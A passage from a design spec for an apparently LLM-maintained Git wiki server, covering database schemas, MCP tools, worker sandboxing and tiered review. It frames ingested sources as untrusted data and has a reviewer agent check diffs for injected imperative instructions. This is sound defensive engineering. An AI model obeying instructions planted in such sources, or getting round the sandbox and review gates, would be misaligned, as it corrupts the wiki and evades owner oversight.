  * Reader pool (`MaxOpenConns(8)`): `file:${LECTERN_DATA_DIR}/db/index.db?mode=ro&_pragma=busy_timeout(5000)&_pragma=query_only(1)&_pragma=foreign_keys(1)`

### Derived Index Database: `index.db`

```sql
CREATE TABLE meta (
    key   TEXT PRIMARY KEY,
    value TEXT NOT NULL
);
-- Keys: 'schema_version', 'indexed_commit_sha', 'indexed_at'

CREATE TABLE pages (
    id           INTEGER PRIMARY KEY,         -- stable rowid for external-content FTS5
    path         TEXT NOT NULL UNIQUE,        -- canonical repo-root path, e.g. 'wiki/concepts/mvcc.md'
    page_type    TEXT NOT NULL,               -- 'entity' | 'concept' | 'source' | 'synthesis' | 'hub'
    status       TEXT NOT NULL,               -- 'active' | 'stub' | 'deprecated' | 'disputed'
    title        TEXT NOT NULL,
    summary      TEXT NOT NULL DEFAULT '',
    created      TEXT,                        -- ISO-8601 date
    updated      TEXT,                        -- ISO-8601 date
    file_sha256  TEXT NOT NULL,               -- SHA-256 of FULL file bytes (frontmatter + body)
    line_count   INTEGER NOT NULL,
    word_count   INTEGER NOT NULL,
    aliases_text TEXT NOT NULL DEFAULT '',    -- space-joined aliases for FTS5
    tags_text    TEXT NOT NULL DEFAULT '',    -- space-joined tags for FTS5
    body_text    TEXT NOT NULL                -- stripped plain text for FTS5 + snippet()
);

CREATE TABLE aliases (
    alias_norm TEXT PRIMARY KEY,              -- normAlias(s): NFC → lower → trim → collapse ws/_/- to '-'
    page_path  TEXT NOT NULL REFERENCES pages(path) ON DELETE CASCADE
);
-- Populated with deduplicated union of explicit frontmatter aliases, normalized title, and filename stem
CREATE INDEX idx_aliases_page ON aliases(page_path);

CREATE TABLE tags (
    tag       TEXT NOT NULL,
    page_path TEXT NOT NULL REFERENCES pages(path) ON DELETE CASCADE,
    PRIMARY KEY (tag, page_path)
);
CREATE INDEX idx_tags_page ON tags(page_path);

CREATE TABLE links (
    source_path TEXT NOT NULL REFERENCES pages(path) ON DELETE CASCADE,
    ordinal     INTEGER NOT NULL,             -- preserves multiple links to same target/fragment
    target_path TEXT NOT NULL,                -- canonical repo-root path ('wiki/...' or 'raw/...')
    target_kind TEXT NOT NULL,                -- 'wiki' | 'raw'
    fragment    TEXT NOT NULL DEFAULT '',
    link_text   TEXT NOT NULL DEFAULT '',
    resolved    INTEGER NOT NULL,             -- 1 if target exists, 0 if red link
    PRIMARY KEY (source_path, ordinal)
);
CREATE INDEX idx_links_target ON links(target_path, resolved);
CREATE INDEX idx_links_pair ON links(source_path, target_path);

CREATE TABLE headings (
    page_path TEXT NOT NULL REFERENCES pages(path) ON DELETE CASCADE,
    ordinal   INTEGER NOT NULL,
    level     INTEGER NOT NULL,
    slug      TEXT NOT NULL,
    text      TEXT NOT NULL,
    PRIMARY KEY (page_path, ordinal)
);

-- External-content FTS5 table: supports standard DELETE/UPDATE and snippet()/highlight()
CREATE VIRTUAL TABLE pages_fts USING fts5(
    title,
    aliases_text,
    tags_text,
    summary,
    body_text,
    content='pages',
    content_rowid='id',
    tokenize='porter unicode61'
);

CREATE TRIGGER pages_ai AFTER INSERT ON pages BEGIN
    INSERT INTO pages_fts(rowid, title, aliases_text, tags_text, summary, body_text)
    VALUES (new.id, new.title, new.aliases_text, new.tags_text, new.summary, new.body_text);
END;

CREATE TRIGGER pages_ad AFTER DELETE ON pages BEGIN
    INSERT INTO pages_fts(pages_fts, rowid, title, aliases_text, tags_text, summary, body_text)
    VALUES ('delete', old.id, old.title, old.aliases_text, old.tags_text, old.summary, old.body_text);
END;

CREATE TRIGGER pages_au AFTER UPDATE ON pages BEGIN
    INSERT INTO pages_fts(pages_fts, rowid, title, aliases_text, tags_text, summary, body_text)
    VALUES ('delete', old.id, old.title, old.aliases_text, old.tags_text, old.summary, old.body_text);
    INSERT INTO pages_fts(rowid, title, aliases_text, tags_text, summary, body_text)
    VALUES (new.id, new.title, new.aliases_text, new.tags_text, new.summary, new.body_text);
END;
```

**Incremental Re-Indexing:**
* On every commit to `main` (or pull from remote), diff `git diff --name-status <indexed_commit_sha>..HEAD`.
* Upsert changed pages inside one transaction using **`INSERT INTO pages (...) VALUES (...) ON CONFLICT(path) DO UPDATE SET ...`** (**never** `INSERT OR REPLACE`, which rotates `pages.id` and disrupts FTS5 rowid stability). Because `DO UPDATE` preserves `pages.id` and does not fire `ON DELETE CASCADE`, explicitly execute `DELETE FROM {aliases,tags,links,headings} WHERE page_path = ?` before re-inserting child rows for each updated page. Deleted paths use `DELETE FROM pages WHERE path = ?` (cascading to child tables and firing `pages_ad`). Exclude server-generated `wiki/index.md`, `wiki/indices/**`, and `wiki/logs/**` from `pages` so generated directories do not pollute search results.
* Recompute `links.resolved` for existing edges pointing at any added/deleted path, then update `meta.indexed_commit_sha`.
* On startup, if `meta.indexed_commit_sha` is missing or not an ancestor of `HEAD`, run a full rebuild.

**FTS5 Query Sanitization & Tiered Fallback:**
Never pass raw LLM/user strings directly into `pages_fts MATCH ?`. Strip/quote FTS5 syntax characters (`:`, `"`, `-`, `*`, `(`, `)`, `^`, and reserved boolean words `AND`/`OR`/`NOT`/`NEAR`) into safe quoted tokens and run in order until `limit` is satisfied:
1. Exact normalized match on `pages.title` or `aliases.alias_norm`.
2. Phrase / implicit `AND` BM25 query over `pages_fts` returning `snippet()`.
3. Quorum / `OR` BM25 fallback when multi-word queries miss a synonym.

**Post-M5 Hybrid Similarity Extension (Derived Only):**
Once the wiki exceeds ~1,000–5,000 pages, add an optional derived table in `index.db` (either MinHash LSH band signatures for zero-ML near-duplicate detection or vector embeddings via `sqlite-vec`) populated during incremental indexing to enable hybrid search and `O(log N)` consolidation candidate generation—without adding any non-Markdown state to Git.

### Durable State Database: `state.db`

```sql
CREATE TABLE pat_tokens (
    id           TEXT PRIMARY KEY,            -- UUIDv7
    label        TEXT NOT NULL UNIQUE,
    token_prefix TEXT NOT NULL,               -- display prefix only
    token_hash   TEXT NOT NULL UNIQUE,        -- hex SHA-256 of full bearer token
    scopes_json  TEXT NOT NULL,
    trust_level  TEXT NOT NULL DEFAULT 'external_untrusted', -- 'owner_trusted' | 'external_untrusted'
    created_at   TEXT NOT NULL,
    expires_at   TEXT,
    last_used_at TEXT,
    revoked_at   TEXT
);

CREATE TABLE sessions (
    id_hash      TEXT PRIMARY KEY,            -- SHA-256 of __Host-wiki_session cookie value
    subject      TEXT NOT NULL,               -- immutable upstream OIDC sub
    email        TEXT NOT NULL,
    csrf_token   TEXT NOT NULL,
    created_at   TEXT NOT NULL,
    expires_at   TEXT NOT NULL
);

CREATE TABLE oidc_transactions (
    state_hash       TEXT PRIMARY KEY,        -- SHA-256 of upstream OIDC state
    nonce            TEXT NOT NULL,
    code_verifier    TEXT NOT NULL,
    auth_req_json    TEXT NOT NULL,           -- original /oauth/authorize params (empty for direct Web UI login)
    cookie_bind_hash TEXT NOT NULL,           -- SHA-256 of AEAD-sealed __Host-wiki_oidc_tx cookie token
    created_at       TEXT NOT NULL,
    expires_at       TEXT NOT NULL            -- 10m TTL
);

-- Embedded OAuth 2.1 AS tables
CREATE TABLE oauth_clients (
    client_id      TEXT PRIMARY KEY,          -- static ID or CIMD URL
    client_name    TEXT NOT NULL,
    client_kind    TEXT NOT NULL,             -- 'static' | 'cimd' | 'dcr'
    secret_hash    TEXT,                      -- NULL for public PKCE clients
    redirect_uris  TEXT NOT NULL,             -- JSON array
    allowed_scopes TEXT NOT NULL,             -- JSON array
    trust_level    TEXT NOT NULL DEFAULT 'external_untrusted',
    metadata_json  TEXT NOT NULL DEFAULT '{}',
    fetched_at     TEXT,
    created_at     TEXT NOT NULL,
    revoked_at     TEXT
);

CREATE TABLE oauth_auth_codes (
    code_hash      TEXT PRIMARY KEY,
    client_id      TEXT NOT NULL REFERENCES oauth_clients(client_id) ON DELETE CASCADE,
    redirect_uri   TEXT NOT NULL,
    resource       TEXT NOT NULL,
    scopes_json    TEXT NOT NULL,
    code_challenge TEXT NOT NULL,             -- S256 only
    subject        TEXT NOT NULL,
    expires_at     TEXT NOT NULL,
    consumed_at    TEXT
);

CREATE TABLE oauth_refresh_tokens (
    token_hash     TEXT PRIMARY KEY,
    family_id      TEXT NOT NULL,             -- replay detection revokes entire family
    client_id      TEXT NOT NULL REFERENCES oauth_clients(client_id) ON DELETE CASCADE,
    resource       TEXT NOT NULL,
    scopes_json    TEXT NOT NULL,
    subject        TEXT NOT NULL,
    created_at     TEXT NOT NULL,
    expires_at     TEXT NOT NULL,
    revoked_at     TEXT,
    replaced_by    TEXT
);
CREATE INDEX idx_refresh_family ON oauth_refresh_tokens(family_id);

CREATE TABLE oauth_revoked_jti (
    jti        TEXT PRIMARY KEY,
    expires_at TEXT NOT NULL
);

CREATE TABLE consolidation_batches (
    id             TEXT PRIMARY KEY,          -- UUIDv7
    base_sha       TEXT NOT NULL,
    target_sha     TEXT NOT NULL,
    status         TEXT NOT NULL,             -- 'running' | 'completed' | 'completed_with_quarantine' | 'partial_failed'
    advance_cursor INTEGER NOT NULL DEFAULT 1, -- 0 when truncated by max_jobs_per_batch
    created_at     TEXT NOT NULL,
    completed_at   TEXT
);
CREATE UNIQUE INDEX idx_consolidation_running
    ON consolidation_batches(status)
    WHERE status = 'running';

CREATE TABLE consolidation_target_failures (
    target_key     TEXT PRIMARY KEY,
    failure_count  INTEGER NOT NULL DEFAULT 0,
    quarantined_at TEXT,
    last_error     TEXT,
    updated_at     TEXT NOT NULL
);

CREATE TABLE jobs (
    id                 TEXT PRIMARY KEY,      -- UUIDv7 (branch job/<id> & review/<id>)
    idempotency_key    TEXT,                  -- scoped per (submitted_by, provider)
    batch_id           TEXT REFERENCES consolidation_batches(id),
    job_type           TEXT NOT NULL,         -- 'ingest_source' | 'propose_knowledge' | 'patch_page' | 'pr_revision' | 'consolidate_*'
    phase              TEXT NOT NULL DEFAULT 'compile', -- 'compile' | 'review' | 'commit_ready'
    status             TEXT NOT NULL,         -- 'queued' | 'leased' | 'review_queued' | 'review_leased' | 'commit_ready' | 'committed' | 'awaiting_human' | 'revision_needed' | 'merged' | 'rejected' | 'failed'
    submitted_by       TEXT NOT NULL,
    provider           TEXT NOT NULL,
    auth_method        TEXT NOT NULL,
    trust_level        TEXT NOT NULL,         -- computed effective_trust: 'owner_trusted' | 'external_untrusted'
    payload_json       TEXT NOT NULL,
    target_paths       TEXT NOT NULL DEFAULT '[]',
    base_commit        TEXT,
    result_commit      TEXT,
    review_tier        TEXT,                  -- 'A' | 'B' | 'C'
    escalate_tier_b    INTEGER NOT NULL DEFAULT 0,
    review_notes       TEXT,
    pr_number          INTEGER,
    pr_branch          TEXT,
    pr_url             TEXT,
    pr_revision_count  INTEGER NOT NULL DEFAULT 0,
    last_pr_review_id  INTEGER NOT NULL DEFAULT 0,
    last_pr_comment_id INTEGER NOT NULL DEFAULT 0,
    t1_retries         INTEGER NOT NULL DEFAULT 0,
    review_attempts    INTEGER NOT NULL DEFAULT 0,
    attempts           INTEGER NOT NULL DEFAULT 0,
    max_attempts       INTEGER NOT NULL DEFAULT 3,
    lease_owner        TEXT,
    lease_expires      TEXT,
    last_error         TEXT,
    created_at         TEXT NOT NULL,
    updated_at         TEXT NOT NULL
);
CREATE UNIQUE INDEX idx_jobs_idempotency
    ON jobs(submitted_by, provider, idempotency_key)
    WHERE idempotency_key IS NOT NULL;
CREATE INDEX idx_jobs_status ON jobs(status, created_at);
CREATE INDEX idx_jobs_pr ON jobs(pr_number) WHERE pr_number IS NOT NULL;
CREATE INDEX idx_jobs_batch ON jobs(batch_id) WHERE batch_id IS NOT NULL;

CREATE TABLE job_events (
    id         INTEGER PRIMARY KEY AUTOINCREMENT,
    job_id     TEXT NOT NULL REFERENCES jobs(id) ON DELETE CASCADE,
    event_type TEXT NOT NULL,
    actor      TEXT NOT NULL,
    detail     TEXT NOT NULL DEFAULT '{}',
    created_at TEXT NOT NULL
);
CREATE INDEX idx_job_events_job ON job_events(job_id, created_at);

CREATE TABLE sync_state (
    key   TEXT PRIMARY KEY,
    value TEXT NOT NULL
);
-- Keys: 'last_origin_sha', 'last_consolidation_sha', 'last_consolidation_run_at', 'last_blob_gc_at'
```

**Hourly `state.db` TTL Garbage Collection:** `lectern serve` runs an hourly cleanup sweep purging expired `sessions`, expired `oidc_transactions`, expired/consumed `oauth_auth_codes`, expired `oauth_revoked_jti`, expired `oauth_refresh_tokens`, and unconsented `client_kind = 'dcr'` `oauth_clients` older than `1h`.

---

## 7. MCP Tool Surface & HTTP API Contracts

Both listeners reuse `github.com/modelcontextprotocol/go-sdk` (`mcp.NewStreamableHTTPHandler`) with separate tool registries.

### Public External API (`/mcp` & `/api/v1/blobs`, `:8080`)

`schema/SCHEMA.md` and `wiki/index.md` are exposed as both MCP Resources (`wiki://schema`, `wiki://index`, `wiki://page/{path}`) and Tools for cross-provider compatibility. All write tools execute **synchronous pre-flight validation** (payload size, UTF-8 validity, MIME/blob existence, `base_file_sha256` existence, scoped idempotency check) and return actionable errors immediately rather than silently failing after turn-based chat clients disconnect.

**Streamable HTTP `Origin` Validation & Stateless Mode:**
* Per the MCP Streamable HTTP specification, `/mcp` validates the HTTP `Origin` header: empty `Origin` is permitted for non-browser CLI/server clients; when present, `Origin` must strictly match the configured allowlist (including any secondary PAT-only hostnames, without altering the canonical OAuth `resource` URI).
* Run `/mcp` in **stateless** Streamable HTTP mode in `go-sdk` (eliminating reconnect errors across server restarts). If stateful `Mcp-Session-Id` tracking is ever enabled, cryptographically bind every session ID to `Principal.GrantID`.

| Endpoint / Tool | Scope | Parameters | Returns / Behavior |
| :--- | :--- | :--- | :--- |
| `POST /api/v1/blobs` | `wiki:ingest` | Streaming HTTP body + `Content-Type` | Web UI & local CLI (`lectern ingest`) archival upload endpoint. Streams attachment directly to `blobs/sha256/`, validates MIME allowlist & quotas, scans textual blobs (`text/*`, `application/json`, `application/xml`, `+json`/`+xml` declared or sniffed) with `T1-SECRET` before commit (`400` + `SECURITY [T1-SECRET]`), refreshes `mtime` (`os.Chtimes`) on dedup, returns `{blob_sha256, bytes, mime}`. |
| `POST /api/v1/reviews/{id}/revise` | `wiki:admin` | `{comment, path?, line?}` | Local Tier C revision endpoint (`awaiting_human` / `revision_needed` → `queued` `pr_revision`). Validates non-empty UTF-8 `comment` (≤ `16 KiB`), runs Gate 2 `T1-SECRET` scan, validates optional `path` via `CheckWorkerWritePath` + kebab-case `.md` slug, and never logs raw comment bodies in `job_events`. |
| `wiki_get_index` | `wiki:read` | `{}` | Bounded top-level `wiki/index.md`, links to `wiki/indices/*.md`, `head_commit`, page counts, red-link count. |
| `wiki_get_schema` | `wiki:read` | `{}` | `schema/SCHEMA.md` contents and summary of allowed types/tags/trust rules. |
| `wiki_search` | `wiki:read` | `{query, page_type?, tags?, limit?=10, include_pending?=true}` | Sanitized tiered FTS5 BM25 hits with `snippet()`, canonical paths, aliases, and matching active proposals flagged `status: "pending"`. `include_pending=true` queries `state.db` exclusively via `idx_jobs_status` (`WHERE status IN ('queued','leased','review_queued','review_leased','commit_ready','awaiting_human','revision_needed')`) and merges in Go memory (never scanning terminal rows). |
| `wiki_get_page` | `wiki:read` | `{path_or_alias, include_backlinks?=true}` | Frontmatter, raw Markdown, `head_commit`, **`file_sha256`** (full file bytes), outgoing links, backlinks, and active pending jobs (queried via `idx_jobs_status`). |
| `wiki_get_neighbors` | `wiki:read` | `{path, depth?=1, direction?="both"}` | Bounded N-hop subgraph (`depth <= 2`, node cap `40`) with titles/summaries and edge directions. |
| `wiki_get_change_status` | `wiki:read` | `{change_id}` | Job status, `phase`, `review_tier`, `result_commit`, `pr_url`, sanitized `job_events`. |
| `wiki_submit_source` | `wiki:ingest` | `{title, content_markdown, source_uri?, blob_sha256?, self_authored?=false, notes?, idempotency_key?}` | `content_markdown` is **required (non-empty)** in v1 (≤ `2 MiB`). Computes `effective_trust = min(Principal.TrustLevel, SourceTrust)`—defaults to `external_untrusted` whenever `source_uri` is non-empty or `self_authored` is false. Server materializes `raw/YYYY/MM/<slug>--<hash8>.md` deterministically prior to worker lease; enqueues `ingest_source`. Returns `{change_id, status: "queued"}`. |
| `wiki_propose_knowledge` | `wiki:propose` | `{summary, claims_markdown, source_refs?[], hinted_paths?[], self_authored?=false, idempotency_key?}` | `claims_markdown` is **required (non-empty, ≤ `2 MiB`)**. Computes `effective_trust = min(Principal.TrustLevel, Payload.SourceTrust, min_trust(source_refs))`. Server deterministically materializes `claims_markdown` as `raw/YYYY/MM/proposal-<slug>--<hash8>.md` prior to compilation (guaranteeing every active `wiki/` page has ≥ 1 auditable `raw/` `sources:` entry); enqueues `propose_knowledge`. Returns `{change_id, status: "queued"}`. |
| `wiki_propose_patch` | `wiki:propose` | `{path, base_commit, base_file_sha256, updated_markdown, reason, idempotency_key?}` | Full-file patch with `file_sha256` optimistic concurrency check. For `owner_trusted` principals, `lectern-server` runs deterministic `git merge-file` + Tier 1 **in-process on `origin-host`** and returns `{change_id, status: "committed", result_commit}` synchronously on clean merge (enqueueing to `lectern worker` with `escalate_tier_b = 1` on conflict). External/untrusted callers always enqueue for Tier B review. |

*No raw filesystem tools, delete tools, shell tools, or direct `schema/`/`indices/`/`logs/` write tools are exposed externally.*

### Internal Worker Control Plane (`/internal/jobs/*`, `:8081`, `LECTERN_WORKER_SECRET` + Source IP Allowlist)

Coordinates multi-phase job execution (`compile` → in-place `retry_t1` → `review` → `commit_ready`) between `lectern-server` and `lectern worker` without exposing Git, SQLite, or secrets to the worker host:

| Endpoint | Request | Response / State Transition |
| :--- | :--- | :--- |
| `POST /internal/jobs/claim` | `{worker_id, roles: ["compile"\|"review"]}` (optional `?wait=25s` long-poll) | Enforces `max_concurrent_mutators = 1` (parallel read-only reviews allowed via `max_concurrent_reviewers = 2`). Claiming `status = 'queued'` (`phase = 'compile'`) creates/resets worktree at `base_commit`, materializes server-side `raw/` file if `ingest_source`/`propose_knowledge`, sets `status = 'leased'`, and returns `{job_id, phase, role, ephemeral_token, lease_expires, deadline, retry_diagnostics?}`. Claiming `status = 'review_queued'` (`phase = 'review'`) **preserves the compiled worktree untouched**, sets `status = 'review_leased'`, and mints a read-only `reviewer` token. |
| `POST /internal/jobs/{id}/heartbeat` | `{worker_id}` | Extends `lease_expires` while `< deadline`; returns `{lease_expires, cancel: bool}`. |
| `POST /internal/jobs/{id}/complete` | `{worker_id, agent_output_json}` | Revokes current ephemeral token. For `phase = 'compile'`: runs Tier 1 scoped to job-touched files (`payload.RawPath` + `diff.ModifiedPaths`); if Gate 4 detects `T1-SECRET` on `payload.RawPath` or after `t1_retries >= MaxT1Retries`, wipes the tainted worktree and records `t1_secret_quarantined` without committing (reverting `pr_revision` jobs with a clean `review/<id>` branch to `revision_needed`, otherwise `failed` with review-artifact cleanup). For other Tier 1 diagnostics while `t1_retries < 2`, keeps the dirty worktree intact, increments `t1_retries`, mints a fresh `compiler` token, and returns `{outcome: "retry_t1", diagnostics, ephemeral_token, lease_expires, deadline}` for an in-place fix-up turn. On Tier 1 pass: Tier A → `commit_ready` (runs 4-step Git protocol); Tier B → preserves worktree, sets `phase = 'review'`, `status = 'review_queued'`; Tier C → pushes `review/<id>` + opens PR (`awaiting_human`). For `phase = 'review'`: `approve` → `phase = 'commit_ready'`, `status = 'commit_ready'`; `escalate_human` → Tier C PR. |
| `POST /internal/jobs/{id}/fail` | `{worker_id, error, retryable}` | Revokes ephemeral token and executes phase-aware failure recovery (same rules as lease reaper in §8). |

### Internal Worker MCP (`/worker/mcp`, `:8081`, Ephemeral Per-Job Token)

| Tool | Allowed Roles | Behavior |
| :--- | :--- | :--- |
| `worktree_get_job` | `compiler`, `reviewer`, `consolidator` | Job payload, `trust_level`, PR review comments (if `pr_revision`), role prompt constraints, remaining tool-call budget. |
| `worktree_list_files` | `compiler`, `reviewer`, `consolidator` | Canonical paths in the worktree (`wiki/`, `raw/`, `schema/`). |
| `worktree_read_file` | `compiler`, `reviewer`, `consolidator` | File contents with line numbers and `file_sha256`. |
| `worktree_diff` | `compiler`, `reviewer`, `consolidator` | Unified `git diff` against job `base_commit` (covering committed `job/<id>` and unstaged worktree edits) plus metrics (`pages_modified`, `existing_wiki_modified`, `deletions`, `max_deletion_ratio`). |
| `read_raw_source` | `compiler`, `reviewer`, `consolidator` | Reads `raw/` Markdown (wrapped with explicit untrusted-data framing and `trust_level` metadata). |
| `search_index` | `compiler`, `reviewer`, `consolidator` | Sanitized FTS5 + aliases + red links + orphans, **overlaying dirty worktree changes**. |
| `get_neighbors` | `compiler`, `reviewer`, `consolidator` | N-hop link graph lookup, **overlaying dirty worktree changes**. |
| `worktree_edit_file` | `compiler`, `consolidator` | Surgical unique substring replacement (`path`, `old_text`, `new_text`). Rejects `raw/**`, `schema/**`, and generated index/log paths. Fails cleanly if `old_text` matches 0 or >1 times. |
| `worktree_update_frontmatter` | `compiler`, `consolidator` | Structured YAML metadata patch (`path`, `patch`) auto-canonicalized on write. Rejects `raw/**`, `schema/**`, and generated paths. |
| `worktree_write_file` | `compiler`, `consolidator` | Creates new `wiki/` files or executes intentional full rewrites. **Hard-rejects all `raw/**`**, `schema/**`, `wiki/index.md`, `wiki/indices/**`, and `wiki/logs/**` (`raw/` is 100% server-materialized). |
| `worktree_delete_file` | `compiler`, `consolidator` | Deletes a `wiki/` file in the worktree (`path`, `replaced_by_paths?[]`). Rejects `raw/**`, `schema/**`, and generated paths. When `replaced_by_paths` is supplied, Tier 1 (`T1-DELETE`) verifies targets exist, zero inbound links remain, and all `sources:` are retained (verified split/merge → Tier B; bare deletion → Tier C). |
| `worktree_rename_page` | `compiler`, `consolidator` | Atomic move within `wiki/` + worktree-overlay-aware inbound/outbound mask-based CommonMark/GFM span rewrite. Rejects `raw/**` and `schema/**`. |
| `worktree_validate` | `compiler`, `consolidator` | Executes Tier 1 deterministic validator against the worktree and returns structured per-file diagnostics. |

`reviewer` tokens are strictly read-only at the authorization layer; calling any mutating tool returns JSON-RPC error `-32003 Forbidden`.

---

## 8. Worker State Machine, Review Tiers, GitHub Sync & Consolidation

### Execution Pipeline

```text
  enqueue (MCP / consolidation planner / PR comment)
      │
      ├── owner_trusted patch_page? ──▶ IN-PROCESS on `lectern-server` (no worker lease):
      │      git cat-file blob <base_commit>:<path> → git merge-file → Tier 1 Validator
      │      ├── clean merge & pass ──▶ 4-step Git protocol (single commit incl. indices/logs)
      │      │                          → return `committed` synchronously
      │      └── conflict / T1 fail ──▶ enqueue to `lectern worker` with `escalate_tier_b = 1`
      │
      ▼  (Work-conserving dispatch; default max_concurrent_mutators=1, max_concurrent_reviewers=2)
  [queued / compile] ──▶ POST /internal/jobs/claim:
      │                   create worktree at base_commit + materialize read-only `raw/` (if source/proposal)
      │                   + mint compiler/consolidator token → status='leased'
      │
      └── semantic / conflict job ──▶ worker agent ──▶ POST /internal/jobs/{id}/complete
                                         ▲  │            │
                                         └──┘            ├── Gate 4 T1-SECRET (raw/ or retries exhausted):
                                     (in-place           │     wipe worktree, audit t1_secret_quarantined
                                      retry_t1)          │     (pr_revision w/ clean review/<id> → revision_needed; else failed)
                                                         ├── T1 fail & t1_retries < 2:
                                                         │     keep dirty worktree, return `retry_t1`
                                      retry_t1)          ├── T1 exhausted / Tier C ──▶ push review/<id>, open PR (awaiting_human)
                                                         ├── Tier B ──▶ keep worktree intact:
                                                         │              phase='review', status='review_queued'
                                                         │              ──▶ claim (read-only reviewer token, review_leased)
                                                         │              ──▶ escalate_human → Tier C PR
                                                         │              └── approve ──▶ commit_ready
                                                         └── Tier A ──▶ phase='commit_ready', status='commit_ready'
                                                                        ──▶ 4-step Git commit/rebase/push/ff-only
                                                                        (transient push err stays `commit_ready`;
                                                                         rebase conflict advances base_commit → `queued`)
```

### Pluggable Agent Executor Contract

`lectern worker` decouples orchestration from the specific LLM CLI harness behind a minimal interface:

* Receives `{job_id, role, mcp_url, ephemeral_token, output_schema_path, timeout}`.
* Runs under a dedicated unprivileged OS UID with a **per-job isolated `HOME`**, empty sandbox working directory, OS-level network egress restricted to the worker MCP endpoint and LLM provider API, and MCP configuration containing **only** `/worker/mcp` with `Authorization: Bearer <ephemeral_token>` and non-interactive tool approval scoped exclusively to those MCP tools.
* Unconditionally removes the per-job directory and credentials on exit/timeout/cancel while `lectern-server` simultaneously revokes the ephemeral token.
* For **Tier B review**, invokes a fresh context with a read-only `reviewer` token returning strict JSON:
  ```json
  {
    "verdict": "approve | escalate_human",
    "findings": [
      { "severity": "blocker | warn", "path": "wiki/...", "issue": "..." }
    ],
    "summary": "Justification referencing verified raw/ sources and prompt-injection check."
  }
  ```

### Hardened Risk-Gated 3-Tier Policy (`schema/policy.yaml`)

| Tier | Deterministic Conditions | Action |
| :--- | :--- | :--- |
| **Tier A** (Auto-Commit) | Passes Tier 1; **`effective_trust == owner_trusted`** (zero `external_untrusted` content lands unreviewed on `main`); zero `schema/**`, existing `raw/**`, or generated index/log edits; zero deletions; `pages_modified <= 10`; `max_page_deletion_ratio < 0.20`; no merge conflict or `escalate_tier_b`. | Acquire repo mutex, rebase, stage regenerated indices/logs in the same commit with trailers, push `main`, incrementally re-index. |
| **Tier B** (On-Demand Adversarial Review) | **All** jobs with `effective_trust == external_untrusted` (including initial `wiki/sources/<slug>.md` creation); any `external_untrusted` `wiki_propose_patch`; 3-way merge conflict; pre-push rebase conflict (`escalate_tier_b = 1`); verified split/merge deletion (`T1-DELETE` passed with `replaced_by_paths`); `pages_modified > 10`; large cross-page syntheses/merges. | Fresh-context read-only `reviewer` audits `worktree_diff()` against cited `raw/` sources for grounding, silent deletions, and injected imperative instructions. `approve` → commit path; `escalate_human` → Tier C. |
| **Tier C** (Human Review PR) | Any `schema/**` or existing `raw/**` mutation; any bare page deletion (no verified `replaced_by_paths`); `max_page_deletion_ratio >= 0.30`; Tier B escalation; Tier 1 retry exhaustion. | Push `review/<job_id>` to remote, open/update GitHub PR with actor, `effective_trust`, diff metrics, `raw/` sources, and Tier B findings. Status becomes `awaiting_human`. |

### 4-Step Git Worktree Commit Protocol, Lease Reaper & Recovery

Because worker MCP tools edit unstaged files inside `${LECTERN_DATA_DIR}/worktrees/<job_id>` while `${LECTERN_DATA_DIR}/repo` has `main` checked out (preventing linked worktrees from checking out `main`), every local commit to `main` follows this exact 4-step sequence:

1. **Pre-mutex branch commit:** Stage and commit dirty worktree edits onto temporary branch `job/<job_id>` (if `git status --porcelain` is empty, abort/complete as a no-op without an empty commit).
2. **Under repo mutex (`15s` timeout on remote Git ops):**
   * `git -C <repo> fetch origin main`
   * `git -C <worktree> rebase origin/main`
   * Re-run Tier 1 validation against `<worktree>`, regenerate `wiki/index.md`, `wiki/indices/*.md`, and `wiki/logs/YYYY-MM.md` inside `<worktree>`, stage, and run `git -C <worktree> commit --amend` with structured trailers.
   * **Rebase conflict or post-rebase Tier 1 failure (never run an LLM inside the mutex):** Execute `git -C <worktree> rebase --abort`, **release the mutex**, update **`jobs.base_commit` to the new `origin/main` SHA** (preventing infinite stale-ancestor conflict loops), remove the stale worktree (re-generating 3-way conflict markers against new `HEAD` for `patch_page`), and reset to `phase = 'compile'`, `status = 'queued'`, `escalate_tier_b = 1`.
3. **Remote-first atomic push (`15s` timeout):**
   * Run `git -C <worktree> push origin job/<job_id>:refs/heads/main`.
   * On non-fast-forward rejection (a GitHub PR merged after `fetch`), retry Step 2 once before abort/requeue.
   * On transient network / GitHub 5xx / timeout error: release mutex, **leave `<worktree>` and `job/<job_id>` intact in `phase = 'commit_ready'`, `status = 'commit_ready'`**, and retry Steps 2–4 with exponential backoff—never re-running `compiler` or `reviewer`. `${LECTERN_DATA_DIR}/repo` `main` stays untouched until push succeeds.
4. **Local fast-forward & reindex:** Run `git -C <repo> merge --ff-only job/<job_id>` (updating ref and working tree atomically), run incremental `index.db` catch-up, mark job `'committed'`, remove `<worktree>`, run `git worktree prune`, and delete `job/<job_id>`.

**Concurrency & Phase-Aware Lease Reaper (30s ticker + startup recovery):**
* **Default concurrency:** `max_concurrent_mutators = 1` (parallel read-only reviews allowed via `max_concurrent_reviewers = 2`) to eliminate self-inflicted rebase churn across shared hubs and backlinks.
* Expired `leased` (`phase = 'compile'`): resets worktree (`git reset --hard && git clean -fd`), increments `attempts`, returns to `queued` (or `'failed'` if `attempts >= max_attempts`).
* Expired `review_leased` (`phase = 'review'`): **preserves the compiled worktree untouched**, increments `review_attempts`, returns to `review_queued` (or escalates to Tier C if `review_attempts >= max_attempts`).
* Startup reconciliation retries any `commit_ready` jobs, removes orphaned directories in `worktrees/` not owned by active `review_queued`/`review_leased`/`commit_ready` jobs, runs `git worktree prune`, and deletes orphaned `job/*` branches.

### Hardened GitHub PR Synchronization

* **Linear history:** Branch protection on `main` enforces squash or rebase merges.
* **Outbound polling (no inbound webhook surface):** Polls open `review/*` PRs every 60s via GitHub REST API.
  * **Merged:** Fetch/fast-forward `origin/main`, incrementally re-index `index.db`, prune worktree, mark job `merged`. Under the repo mutex, check whether generated `wiki/index.md`, `wiki/indices/*.md`, or `wiki/logs/YYYY-MM.md` differ from `HEAD`; if stale, commit and push one deterministic `wiki: update generated indices` commit with trailer `Generated-Sync: true`.
  * **Closed unmerged:** Mark job `rejected`, clean up worktree.
  * **Revision requests / comments:** Filter **strictly** by the owner's configured immutable numeric GitHub `user.id` (ignoring bots and all other accounts). Track monotonic integer `last_pr_review_id` and `last_pr_comment_id` cursors per PR (never wall-clock timestamps). Enqueue `pr_revision` until `pr_revision_count >= max_pr_revisions` (default `3`), after which further revisions require manual push or CLI/Web trigger.
* **Local approval (Web UI / CLI):** `lectern review approve <job_id>` merges `review/<job_id>` under the repo mutex, regenerates indices/logs, re-runs Tier 1, pushes `origin/main`, and re-indexes `index.db`.

### Incremental Nightly Consolidation Planner

